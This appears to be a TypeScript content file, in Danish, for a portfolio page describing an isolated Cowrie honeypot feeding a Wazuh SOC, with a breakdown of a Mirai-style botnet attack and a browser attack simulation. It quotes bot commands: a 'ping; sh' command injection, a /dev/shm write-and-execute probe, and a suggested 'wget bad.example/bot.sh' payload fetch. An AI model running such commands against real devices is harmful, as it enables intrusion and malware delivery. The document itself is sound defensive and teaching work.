import { simRules } from "./honeypot-sim";
import type { Annotation, SectionMeta, Status, Step } from "./write-up";

type Card = { title: string; body: string; status?: Status };

const lede =
	"En [[honeypot]] er en server, der kun findes for at blive angrebet. Min kører [[cowrie|Cowrie]] på en separat VPS og lader som om, den er en sårbar Linux-boks med åben SSH og [[telnet|Telnet]]. Alt, angriberne gør, bliver logget og sendt ind i mit SOC – men containeren, angriberne lander i, kan ikke nå ud til noget.";

export const honeypot = {
	title: "honeypot",
	summary:
		"Cowrie-honeypot på en isoleret VPS. Fanger rigtige botnet-angreb live og sender dem ind i mit SOC.",
	lede,
	socLink: {
		href: "/soc",
		label: "Honeypotten sender sine data ind i mit SOC",
	},
	stack: [
		"cowrie",
		"docker",
		"ubuntu 26.04",
		"ovhcloud",
		"wazuh-agent 4.14.11",
		"tailscale",
		"ed25519",
	],
};

const terminalResponses: Record<string, string> = {
	"/bin/busybox HISILICON": "applet not found",
};

export const terminal = {
	label: "en rigtig telnet-session fra loggen",
	host: "cowrie · telnet · port 23",
	prompt: "$",
	responses: terminalResponses,
	blocked: "hent payload … blokeret · ingen vej ud",
};

export const heroStats = {
	telnetShare: "telnet-andel · 7 d",
};

export const sections = {
	overview: { title: "overblik" },
	architecture: {
		title: "arkitektur",
		explain: {
			what: "Sådan hænger honeypotten sammen med internettet og med mit SOC.",
			why: "En honeypot skal være let at angribe, men den må aldrig blive en vej ind til mine rigtige maskiner eller et værktøj til at angribe andre.",
			how: "[[cowrie|Cowrie]] kører i en isoleret container på port 22 og 23. Loggen læses af en Wazuh-[[agent]], der sender den til SOC'et over [[tailscale|Tailscale]]. Min egen admin-adgang går en helt anden vej.",
		},
	},
	isolation: {
		title: "isolation og sikkerhedsdesign",
		explain: {
			what: "Lagene, der holder angriberne inde i honeypotten.",
			why: "Angriberne får en shell. Hvis containeren kunne nå ud, kunne de hente malware, angribe andre eller prøve at nå mit SOC.",
			how: "Ingen udgående forbindelser ([[egress]]), en container uden rettigheder og en admin-SSH, der kun findes på Tailscale. Hvert lag er testet.",
		},
	},
	live: {
		title: "live fra honeypotten",
		explain: {
			what: "Rigtige angreb på honeypotten, talt sammen.",
			why: "Det viser, hvad der faktisk rammer en åben server på internettet – ikke hvad man forestiller sig.",
			how: "Kun samlede tal, forsinket mindst en time og [[signature|signeret]] på serveren. Angriber-IP'er bliver aldrig vist, kun hvor mange der er.",
		},
	},
	lab: {
		title: "se og prøv et angreb",
		explain: {
			what: "To rigtige angreb fra min honeypot, afspillet tegn for tegn – og en simulering, hvor du selv er angriberen.",
			why: "Det er nemmere at forstå et angreb, når man har set det fra begge sider: hvad angriberen skriver, og hvad SOC'et ser.",
			how: "Optagelserne er [[asciicast]]-filer fra [[cowrie|Cowrie]] og afspilles som tekst, ikke video. Simuleringen kører kun i din browser og giver de samme alerts som min rigtige opsætning.",
		},
	},
	soc: {
		title: "ind i soc'et",
		explain: {
			what: "Sådan bliver honeypottens logs til alerts i mit SOC.",
			why: "Data, ingen kigger på, er ikke meget værd. Men honeypot-støj må heller ikke drukne alerts fra mine rigtige maskiner.",
			how: "Egne Wazuh-regler med bevidst lave [[level|niveauer]] og [[mitre|MITRE ATT&CK]]-mapping.",
		},
	},
	mirai: {
		title: "anatomien af et mirai-angreb",
		explain: {
			what: "Et rigtigt angreb fra et [[botnet]], trin for trin.",
			why: "Få minutter efter, at honeypotten gik live, kom der Telnet-angreb fra et Mirai-lignende IoT-botnet. Det er en god måde at se, hvordan automatiserede angreb arbejder.",
			how: "Jeg har gennemgået kommandoerne i loggen og mappet hvert trin til en [[kill-chain|kill chain]] og MITRE ATT&CK.",
		},
	},
	rootcheck: {
		title: "58 trojanere, der ikke var trojanere",
		explain: {
			what: "Wazuh mente, at honeypot-serveren var inficeret. Det var den ikke.",
			why: "En alert, man ikke kan stole på, er værre end ingen alert. Men man må heller ikke bare slå en kontrol fra.",
			how: "[[triage|Triage]] i trin: hypotese, bevis og en stærkere kontrol i stedet for den gamle.",
		},
	},
	limitations: {
		title: "begrænsninger og etik",
		explain: {
			what: "Det, tallene ikke kan fortælle, og de regler, jeg selv har sat.",
			why: "En honeypot håndterer andres angreb og data. Det kræver, at man er ærlig om, hvad man gør med dem.",
			how: "Hvert punkt er enten en bevidst grænse eller noget, der er planlagt.",
		},
	},
	roadmap: {
		title: "roadmap",
		explain: {
			what: "Det, jeg vil bygge videre på.",
			why: "Der er meget mere at lære af angrebene end det, jeg ser nu.",
			how: "Planlagt arbejde. Intet af det er lavet endnu.",
		},
	},
} satisfies Record<string, SectionMeta>;

export type SectionId = keyof typeof sections;

export const architecture = {
	title: "honeypot-arkitektur",
	description:
		"Internettet når honeypot-serveren på port 22 og 23, som er bevidst åbne. Der kører Cowrie i en container uden udgående forbindelser. Cowries JSON-log læses af en Wazuh-agent, der sender events til Wazuh manager på soc-01 gennem Tailscale. Min admin-SSH kører på port 2222 og kan kun nås via Tailscale.",
	width: 400,
	height: 560,
	internet: "internet",
	exposedPort: "port 22/23",
	exposedNote: "bevidst åben",
	vps: { name: "honeypot-vps", note: "ovhcloud · ubuntu 26.04" },
	cowrie: {
		name: "cowrie",
		lines: ["ssh + telnet · docker", "read-only · 0 capabilities"],
	},
	noEgress: { label: "ingen vej ud", note: "DOCKER-USER drop" },
	log: "json-log",
	agent: { name: "wazuh-agent", note: "4.14.11 · apt-mark hold" },
	admin: { name: "ssh", note: ":2222" },
	events: "events via tailscale",
	adminLink: ["admin", "kun tailscale"],
	tailnet: { name: "tailscale-netværk", note: "wireguard · privat" },
	soc: { name: "soc-01", note: "wazuh manager" },
	pc: { name: "min pc", note: "admin" },
	caption:
		"Angriberne kan komme ind på port 22/23, men intet kan komme ud af containeren. Events går til SOC'et over Tailscale, og admin-adgangen går en separat vej.",
	annotations: [
		{
			id: "internet",
			title: "bevidst åben",
			body: "Port 22 (SSH) og 23 (Telnet) er åbne for hele internettet med vilje. Det er det eneste, jeg har eksponeret med vilje – og det er netop derfor, det står på sin egen server.",
			marker: [266, 10],
			box: [140, 4, 120, 40],
		},
		{
			id: "cowrie",
			title: "cowrie i docker",
			body: "[[cowrie|Cowrie]] lader som om, den er en rigtig shell. Containeren kører med read-only-filsystem, alle Linux-[[capabilities]] fjernet, `no-new-privileges` og grænser for RAM og processer. Image'et er låst til et præcist SHA-256-digest, ikke `latest`.",
			marker: [280, 132],
			box: [24, 132, 256, 72],
		},
		{
			id: "egress",
			title: "ingen vej ud",
			body: "En `DOCKER-USER`-firewallregel dropper al ny trafik fra honeypot-netværket, så kun svar til angriberne kommer ud. Reglen indlæses af en systemd-service, før Docker starter, så der aldrig er et vindue uden blokering.",
			marker: [384, 150],
			box: [284, 150, 104, 62],
		},
		{
			id: "agent",
			title: "wazuh-agent",
			body: "Læser Cowries JSON-log og sender den til SOC'et via Tailscale. Agenten er `4.14.11` og låst med `apt-mark hold`, ligesom på mine andre Linux-maskiner.",
			marker: [280, 240],
			box: [24, 240, 256, 52],
		},
		{
			id: "admin",
			title: "admin-ssh",
			body: "Den rigtige SSH er flyttet til port `2222` og kan kun nås via Tailscale ([[ufw|UFW]] `default deny`). Kun nøgle-login, ingen root, `AllowUsers` er sat, og OVH's standardbruger er låst.",
			marker: [380, 240],
			box: [296, 240, 84, 52],
		},
		{
			id: "soc",
			title: "soc-01",
			body: "Wazuh manager på min SOC-server modtager honeypottens events over Tailscale. Honeypotten kan sende events til manageren, men containeren kan ikke nå SOC'et.",
			marker: [280, 452],
			box: [24, 452, 256, 72],
		},
	] satisfies Annotation[],
};

export const isolation: (Card & { note?: string })[] = [
	{
		title: "ingen udgående forbindelser",
		body: "En `DOCKER-USER`-regel dropper al ny trafik fra honeypot-netværket. Kun svar til angriberne kommer ud. Reglen indlæses af en systemd-service, før Docker starter.",
		note: "Containeren kan ikke nå internettet: timeout mod `1.1.1.1:443`.",
		status: "verificeret",
	},
	{
		title: "kan ikke nå soc'et",
		body: "Selvom serveren er på mit Tailscale-netværk, kan containeren ikke bruge det. Kun Wazuh-agenten på selve serveren sender til SOC'et.",
		note: "Containeren får timeout mod SOC-serveren via Tailscale.",
		status: "verificeret",
	},
	{
		title: "låst container",
		body: "Read-only-filsystem, alle Linux-[[capabilities]] fjernet, `no-new-privileges` og grænser for RAM og processer.",
	},
	{
		title: "låst image",
		body: "Cowrie-image'et er låst til et præcist SHA-256-digest, ikke `latest`. Så ved jeg præcis, hvilken version der kører, og en ny version kommer ikke ind af sig selv ([[supply-chain|supply-chain-angreb]]).",
	},
	{
		title: "admin-ssh kun via tailscale",
		body: "Rigtig SSH på port `2222`, kun via Tailscale ([[ufw|UFW]] `default deny`). Kun nøgle-login, ingen root, `AllowUsers` er sat, og OVH's standardbruger er låst.",
	},
	{
		title: "host key changed",
		body: "Da port 22 skiftede fra rigtig SSH til honeypotten, fik jeg en „host key changed“-advarsel. Den var planlagt. Det er præcis den advarsel, der fanger et man-in-the-middle-angreb, og grunden til, at man verificerer [[fingerprint|fingeraftryk]].",
	},
];

export const live = {
	unavailable: "Ingen data endnu",
	unavailableNote:
		"Honeypotten er ikke begyndt at sende tal til siden endnu. Når den gør, dukker de op her automatisk.",
	stale: "data forsinket",
	updated: "opdateret",
	footer:
		"Aggregerede tal, forsinket mindst 1 time. Mine egne test-IP'er er filtreret fra på serveren. Signeret med Ed25519 og verificeret her før visning.",
	periods: { h24: "24 t", d7: "7 d" },
	totals: [
		{ key: "connections", label: "forbindelser" },
		{ key: "login_failed", label: "fejlede logins" },
		{ key: "login_success", label: "succesfulde logins" },
		{ key: "commands", label: "kommandoer" },
		{ key: "downloads", label: "download-forsøg" },
		{ key: "unique_ips", label: "unikke IP'er" },
	] as const,
	hourlyRange: { start: "−25 t", end: "−1 t" },
	daily: { total: "forbindelser", part: "unikke IP'er" },
	protocols: { ssh: "ssh", telnet: "telnet" },
	funnel: [
		{ key: "connected", label: "forbundet" },
		{ key: "logged_in", label: "logget ind" },
		{ key: "ran_commands", label: "kørte kommandoer" },
		{ key: "tried_download", label: "forsøgte download" },
	] as const,
	funnelOfFirst: "af alle",
	funnelOfPrev: "af forrige trin",
	top: {
		usernames: "brugernavne",
		passwords: "passwords",
		commands: "kommandoer",
		empty: "intet endnu",
		expand: "vis hele",
	},
	mitreEmpty: "ingen teknikker endnu",
	hints: {
		totals: {
			title: "totaler",
			body: "Forbindelser, logins, kommandoer og download-forsøg i perioden. „Unikke IP'er“ er kun antallet af forskellige angribere – IP'erne selv bliver aldrig vist. Alt er forsinket mindst en time.",
		},
		hourly: {
			title: "forbindelser pr. time · 24 t",
			body: "Forbindelser i hver af de seneste 24 timer, ældste først. Vinduet slutter mindst en time før eksporten.",
		},
		daily: {
			title: "forbindelser pr. dag · 30 d",
			body: "Hver søjle er én dag. Den lyse del er antallet af unikke angriber-IP'er den dag.",
		},
		protocols: {
			title: "ssh vs. telnet · 7 d",
			body: "Hvor mange forbindelser der kom på SSH (port 22) og Telnet (port 23). Telnet bruges mest af IoT-botnets.",
		},
		funnel: {
			title: "funnel · 7 d",
			body: "Hvor mange sessioner der nåede hvert trin: forbundet → logget ind → kørte kommandoer → forsøgte at hente filer. Cowrie accepterer de fleste passwords med vilje, så „logget ind“ fortæller om bottens adfærd, ikke om svage passwords.",
		},
		top: {
			title: "top 10 · 7 d",
			body: "Det, angriberne oftest prøver. Teksten kommer direkte fra angriberne og vises altid som ren tekst. URL'er og IP'er i kommandoer er erstattet med [url] og [ip] på serveren.",
		},
		mitre: {
			title: "mitre-teknikker · 7 d",
			body: "MITRE ATT&CK-teknikker, som Wazuh har mappet honeypottens events til.",
		},
	},
};

export const lab = {
	tabs: { replay: "se et rigtigt angreb", simulate: "vær angriberen" },
	tabsLabel: "vælg visning",
	loading: "indlæser …",
	replay: {
		sessionsLabel: "vælg session",
		base: "/honeypot/sessions/",
		sessions: [
			{
				id: "8479233e49e5",
				file: "8479233e49e5.cast",
				label: "telnet · IoT-botnet",
				intro:
					"En Telnet-session fra 3. december 2026. Botten logger ind som `admin`, og hele forløbet tager under 4 sekunder i afspilningen (pauser over 2 sekunder er forkortet).",
				conclusion:
					"Botten prøver at slippe ud af en router-menu, tjekker for BusyBox og prøver at skrive en fil i tolv mapper efter hinanden. Til sidst tjekker den BusyBox igen og stopper. Der er intet download-forsøg i optagelsen – sandsynligvis fordi svarene ikke passede til den IoT-enhed, den ledte efter.",
			},
			{
				id: "846b68bd9f84",
				file: "846b68bd9f84.cast",
				label: "ssh · honeypot-test",
				intro:
					"En SSH-session fra 3. december 2026. Botten logger ind som `root` og sender 41 kommandolinjer på ca. 19 sekunder (Cowrie talte 69 kommandoer i alt).",
				conclusion:
					"Botten sender unikke `check_…`-tekster og regnestykker og tjekker, at svarene kommer præcis tilbage. Derefter kører den det samme testscript i 14 forskellige shells. Cowrie svarer `!: command not found` otte gange pr. shell – det ville en rigtig shell ikke gøre. Sessionen slutter efter `ksh`-testen uden noget download-forsøg. Den sandsynlige hensigt er at finde ud af, om maskinen er ægte, før den gør mere.",
			},
		],
		controls: {
			play: "afspil",
			pause: "pause",
			speed: "hastighed",
			speeds: [1, 2, 4],
			steps: "trin",
		},
		explanationTitle: "hvad sker der?",
		waiting: "Tryk afspil eller vælg et trin.",
		unknown: "Ingen forklaring endnu.",
		batch: (n: number) => `${n} kommandoer på én gang`,
		more: (n: number) => `+ ${n} mere`,
		likely: "sandsynlig hensigt",
		introLabel: "om sessionen",
		conclusionLabel: "konklusion",
		error: "Optagelsen kunne ikke indlæses.",
	},
	sim: {
		banner:
			"Simulering i din browser, ingen forbindelse til en rigtig server. Opfører sig som min honeypot.",
		terminalLabel: "terminal",
		inputLabel: "skriv en kommando",
		socTitle: "soc-skærm",
		socEmpty: "Ingen alerts endnu.",
		socLabel: "Wazuh-alerts fra simuleringen",
		missionsTitle: "missioner",
		doneLabel: "klaret",
		missionsToggle: { show: "vis missioner", hide: "skjul missioner" },
		missions: {
			login: {
				title: "log ind som root",
				done: "SOC'et så et login (100203) – og de fejlede forsøg før det.",
			},
			whoami: {
				title: "find ud af, hvem du er, og hvilken maskine du er på",
				done: "Hver kommando blev en alert (100204). SOC'et kan se præcis, hvad du skrev.",
			},
			arch: {
				title: "find CPU-arkitekturen",
				done: "Det er det samme, Mirai-botten gør for at vælge sin malware.",
			},
			download: {
				title: "prøv at hente malware",
				done: "Download-forsøget gav en alert på niveau 10 (100205) og blev blokeret af egress-firewallen.",
			},
		},
		hintLogin: "Brugernavn `root`. Alle passwords virker – undtagen `root`.",
		suggestionsLabel: "prøv",
		suggestions: {
			login: ["root"],
			password: ["123456", "admin"],
			shell: [
				"whoami",
				"hostname",
				"uname -a",
				"uname -m",
				"cat /proc/cpuinfo",
				"wget bad.example/bot.sh",
				"help",
			],
		},
		summary: {
			title: "opsummering",
			steps: (done: number, total: number) =>
				`Du gennemførte ${done} af ${total} trin af en kill chain.`,
			alerts: (count: number) => `SOC'et opfangede ${count} alerts`,
			blocked: ", og dit download blev blokeret.",
			notBlocked: ".",
			retry: "prøv igen",
		},
		levelLabel: (level: number) =>
			level >= 12 ? "høj" : level >= 7 ? "mellem" : "lav",
	},
};

export const socRules = {
	caption: "Egne Wazuh-regler for honeypotten",
	headers: { rule: "regel", event: "event", level: "niveau", mitre: "mitre" },
	rules: [
		{ ...simRules.connection, event: "forbindelse" },
		{ ...simRules.failedLogin, event: "fejlet login" },
		{ ...simRules.login, event: "succesfuldt login" },
		{ ...simRules.command, event: "kommando" },
		{ ...simRules.download, event: "download/upload" },
	],
	note: "Niveauerne er bevidst lave, så honeypot-støj aldrig drukner alerts fra mine rigtige maskiner. Høje alerts (niveau 12+) er forbeholdt dem.",
	separation:
		"Honeypotten har sin egen side, og dens trafik tæller ikke med i SOC'ets alert-tal.",
	link: { href: "/soc", label: "se mit SOC" },
};

export const mirai = {
	title: "fra router-menu til malware – blokeret",
	status: "verificeret" as const satisfies Status,
	intro:
		"Alt herunder kommer fra rigtige logs. Botten kører det samme script mod alle, den finder – den ved ikke, at den taler med en honeypot.",
	steps: [
		{
			title: "slip ud af enhedens menu",
			commands: ["enable", "system", "shell", "sh", "ping; sh"],
			body: "Bryder ud af en begrænset router- eller kamera-CLI til en rigtig Linux-shell. `ping; sh` er command injection: menuen tror, den kører ping.",
			mitre: [],
		},
		{
			title: "fingeraftryk",
			commands: ["/bin/busybox HISILICON"],
			body: "Tjekker for [[busybox|BusyBox]]. Svaret „applet not found“ afslører en HiSilicon-baseret IoT-enhed.",
			mitre: [],
		},
		{
			title: "find cpu-arkitektur",
			commands: ["uname -s -v -n -r -m", "cat /proc/self/exe"],
			body: "Læser ELF-headeren for at vælge ARM-, MIPS- eller x86-malware.",
			mitre: ["T1082"],
		},
		{
			title: "find et sted at køre malware",
			commands: [">/dev/shm/.f && chmod 777 /dev/shm/.f && /dev/shm/.f"],
			body: "Prøver mappe efter mappe for at finde én, der både er skrivbar og eksekverbar.",
			mitre: [],
		},
		{
			title: "hent payload",
			commands: [],
			body: "Her ville botten hente sin malware. Det kan den ikke, fordi containeren ikke har nogen udgående forbindelser.",
			mitre: ["T1105"],
			blocked: "blokeret",
		},
	],
	stepsLabel: "kill chain",
};

export const rootcheck = {
	title: "rust-coreutils mod gamle signaturer",
	status: "verificeret" as const satisfies Status,
	facts: [
		{ label: "rootcheck-alerts", value: "58" },
		{ label: "ændrede systemfiler", value: "0" },
		{ label: "ny regel-niveau", value: "10" },
	],
	stepsLabel: "triagen trin for trin",
	steps: [
		{
			title: "observation",
			paragraphs: [
				"Wazuhs [[rootcheck]] rapporterede „Trojaned version of file detected“ 58 gange på honeypot-serveren – for `ls`, `cat`, `chmod`, `chown`, `date`, `echo`, `env`, `uname` og `md5sum`.",
			],
		},
		{
			title: "hypotese",
			paragraphs: [
				"Ubuntu 26.04 er skiftet til de Rust-baserede coreutils (uutils). Rootchecks gamle tekst-signaturer passer ikke til de nye binære filer.",
			],
		},
		{
			title: "bevis",
			paragraphs: [
				"`/usr/bin/ls` peger på `/usr/lib/cargo/bin/coreutils/ls` fra pakken `rust-coreutils`.",
				"[[dpkg-verify]] viste ingen ændrede systemfiler – kun Wazuh-agentens egne konfigurationsfiler. Alle binære filer matcher altså Ubuntus signerede pakker.",
			],
		},
		{
			title: "handling",
			paragraphs: [
				"Det forældede signaturbaserede trojan-tjek er slået fra på den server og erstattet af en stærkere kontrol: Wazuh kører `dpkg --verify` dagligt og sammenligner hver systemfil med Ubuntus kryptografisk signerede pakker.",
				"Egne regler `100210` og `100211` giver en alert på niveau 10 (`T1554`), hvis en systemfil afviger, og ingen alert, når alt er rent.",
			],
		},
	] satisfies Step[],
	lesson:
		"Fjern ikke bare en støjende kontrol. Bevis, at det er støj, og erstat den med noget bedre.",
};

export const limitations: Card[] = [
	{
		title: "succesfulde logins",
		body: "Cowrie accepterer de fleste passwords med vilje, så angriberne kommer videre. „Succesfulde logins“ fortæller derfor om bottens adfærd, ikke om svage passwords.",
		status: "accepteret",
	},
	{
		title: "ingen geolokation",
		body: "Jeg viser endnu ikke, hvor angrebene kommer fra.",
		status: "planlagt",
	},
	{
		title: "forsinket med vilje",
		body: "Data er forsinket mindst en time, så angribere ikke kan bruge siden til at se deres egne angreb i realtid.",
	},
	{
		title: "ingen angriber-ip'er",
		body: "Angriber-IP'er bliver aldrig offentliggjort. Siden viser kun, hvor mange der er.",
	},
	{
		title: "kan ikke angribe andre",
		body: "Honeypotten kan ikke bruges til at angribe andre, fordi containeren ikke har nogen udgående forbindelser.",
	},
];

export const roadmap: { title: string; status: Status }[] = [
	{
		title: "geolokation: land og ASN, kun aggregeret",
		status: "planlagt",
	},
	{
		title: "flere honeypot-typer, fx en falsk webserver",
		status: "planlagt",
	},
	{
		title: "automatisk analyse af malware-hashes uden at køre filerne",
		status: "planlagt",
	},
];
